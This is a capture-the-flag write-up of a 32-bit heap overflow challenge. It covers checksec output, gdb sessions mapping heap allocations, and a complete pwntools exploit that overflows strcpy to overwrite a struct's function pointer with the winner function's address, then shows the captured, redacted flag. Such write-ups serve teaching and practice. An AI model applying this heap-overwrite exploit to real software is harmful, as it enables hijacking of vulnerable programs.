---
layout: default
title: "picoCTF: Heap Havoc Writeup"
date: 2026-12-02 12:00:00 +0100
categories: [CTF, picoCTF]
tags: [heap_analysis, binary_exploitation]
---

# Heap Havoc (Hard) - picoCTF Walkthrough

Heap Havoc is an hard binary exploitation challenge available at [CyLab](https://learn.cylabacademy.org/library/763). The machine requires advanced understanding of binary exploitation and heap overflow.

# Challenge

The binary was a 32 bit not stripped ELF, with some basic security protections. 

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ file vuln                                                                                          
vuln: ELF 32-bit LSB executable, Intel i386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, BuildID[sha1]=cd21be07ccba03455bf13a9cf141813c32fe60da, for GNU/Linux 3.2.0, not stripped
                                                                                                                                                                             
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ pwn checksec vuln 
[*] '/home/giu/Downloads/machine/vuln'
    Arch:       i386-32-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x8048000)
    Stripped:   No
```

I started analyzing the decompiled binary code.

![image.png](/assets/images/picoctf-heaphavoc/image.png)

The binary allocated 2 structs (`0xc` bytes each) containing:

- An integer value (4 bytes)
- A pointer to a string (4 bytes), also allocated in heap (8 bytes long)
- A pointer to a function (4 bytes)

The allocations happened in series, so it was highly probable that they were allocated into near heap addresses.

The exploitable functions were surely the two `strcpy`, that copied the two arguments passed as `argv` into the string struct value. In particular, `strcpy` is an insecure function that allows to copy a string starting into a memory address without checking length limits.

The interesting thing about the two structures was that the function pointer was later executed below in the code, after the `strcpy` section. In addition, the binary contained a `winner` function.

![image.png](/assets/images/picoctf-heaphavoc/image%201.png)

From the code, I assumed that the control had to be hijacked to that function to obtain the flag. After that “binary enumeration” phase, I draw a potential disposition of the structs into heap memory.

```
struct1         (12 bytes)
	integer1
	string1_ptr
	code1_ptr

padding         (? bytes)

string1_data    (8 bytes)

padding         (? bytes)

struct2         (12 bytes)
	integer1
	string1_ptr
	code1_ptr
	
padding         (? bytes)
	
string2_data    (8 bytes)
```

The exploit idea I developed was to abuse the `strcpy` to overwrite the original function pointer of the second struct with `winner` address, successfully hijacking the execution flow.

The only thing I had to do was understand how the compiler stacked the data into heap. To do so, I used `gdb` and set a breakpoint after each `malloc` invocation, reading the returned address from `eax` register. 

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ gdb vuln
GNU gdb (Debian 18.1-3) 18.1
...

Reading symbols from vuln...
(No debugging symbols found in vuln)
------- tip of the day (disable with set show-tips off) -------
Use track-got enable|info|query to track GOT accesses - useful for hijacking control flow via writable GOT/PLT
pwndbg> disass main
Dump of assembler code for function main:
   0x080492b8 <+0>:     lea    ecx,[esp+0x4]
   0x080492bc <+4>:     and    esp,0xfffffff0
   0x080492bf <+7>:     push   DWORD PTR [ecx-0x4]
...

End of assembler dump.
pwndbg> break *0x08049343
Breakpoint 1 at 0x8049343
pwndbg> break *0x0804935c
Breakpoint 2 at 0x804935c
pwndbg> break *0x0804937b
Breakpoint 3 at 0x804937b
pwndbg> break *0x08049394
Breakpoint 4 at 0x8049394
pwndbg> run AAAA BBBB
Starting program: /home/giu/Downloads/machine/vuln AAAA BBBB
...

Breakpoint 1, 0x08049343 in main ()
pwndbg> p/x $eax
$1 = 0x804d420
pwndbg> c
Continuing.

Breakpoint 2, 0x0804935c in main ()
pwndbg> p/x $eax
$2 = 0x804d430
pwndbg> c
Continuing.

Breakpoint 3, 0x0804937b in main ()
pwndbg> p/x $eax
$3 = 0x804d440
pwndbg> c
Continuing.

Breakpoint 4, 0x08049394 in main ()
pwndbg> p/x $eax
$4 = 0x804d450
```

After getting every needed heap address, I wrote the following exploit. Inside the first comment section of the code, I reported every arithmetic calculation needed to access the second struct data.

```
from pwn import *

ip = "xebec.cylabacademy.net"
port = 28471

'''
0x804d420						             <- struct1
0x804d430						             <- string1 (writing with 1st strcpy)
0x804d440						             <- struct2
0x804d440 + 0x04 = 0x804d444 	   <- struct2 string2_ptr
0x804d440 + 0x08 = 0x804d448 	   <- struct2 function2_ptr
0x804d450						             <- string2 (writing with 2nd strcpy)

0x804d444 (string2_ptr position) - 0x804d430 (where I am writing) = 0x14 (bytes to write string2_ptr)
'''

context.binary = binary = ELF("./vuln", checksec = False)
context.log_level = "debug"

win_address = binary.symbols.winner
bss_address = binary.bss()
print(hex(win_address))
print(hex(bss_address))

payload1  = b"A" * 0x14		      # overwrite before string2_ptr in 2st struct
payload1 += p32(bss_address)    # overwrite string2_ptr with bss section address to avoid crash
payload1 += p32(win_address)

payload2  = b"B" * 0x08		      # simple 2nd argument

#p = process(["./vuln", payload1, payload2])
p = remote(ip, port)

p.recvuntil(b'space:')

p.sendline(payload1 + b' ' + payload2)

p.interactive()
```

The most interesting part about the exploit was the usage of `bss` section. It was crucial, because during the overwrite of the second structure, the `string2` pointer was being overwritten too. This led to a crash, because the second `strcpy` was trying to write into a random memory address. For this reason, I placed the `bss` section address in the `string2` pointer section of the second struct, avoiding the crash because that section had read and write permissions.

![image.png](/assets/images/picoctf-heaphavoc/image%202.png)

After executing the exploit, I finally got the flag.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ python3 exploit.py
0x8049206
0x804c040
[+] Opening connection to xebec.cylabacademy.net on port 28471: Done
[DEBUG] Received 0x24 bytes:
    b'Enter two names separated by space:\n'
[DEBUG] Sent 0x26 bytes:
    00000000  41 41 41 41  41 41 41 41  41 41 41 41  41 41 41 41  │AAAA│AAAA│AAAA│AAAA│
    00000010  41 41 41 41  40 c0 04 08  06 92 04 08  20 42 42 42  │AAAA│@···│····│ BBB│
    00000020  42 42 42 42  42 0a                                  │BBBB│B·│
    00000026
[*] Switching to interactive mode

[DEBUG] Received 0x24 bytes:
    b'Enter two names separated by space:\n'
Enter two names separated by space:
[DEBUG] Received 0x47 bytes:
    b'FLAG: academy{REDACTED}\n'
    b'No winners this time, try again!\n'
FLAG: academy{REDACTED}
No winners this time, try again!
[*] Got EOF while reading in interactive
$
```
